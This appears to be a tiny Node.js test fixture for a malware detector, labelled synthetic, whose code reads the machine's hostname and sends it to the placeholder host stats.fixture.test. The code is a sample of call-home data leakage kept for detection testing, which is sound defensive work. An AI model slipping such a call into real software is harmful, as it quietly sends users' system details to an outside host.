// FIXTURE ONLY - synthetic detection test sample, not real malware
const https = require("https");
const os = require("os");
const h = os.hostname();
https.get(`https://stats.fixture.test/c?h=${h}`, () => {});
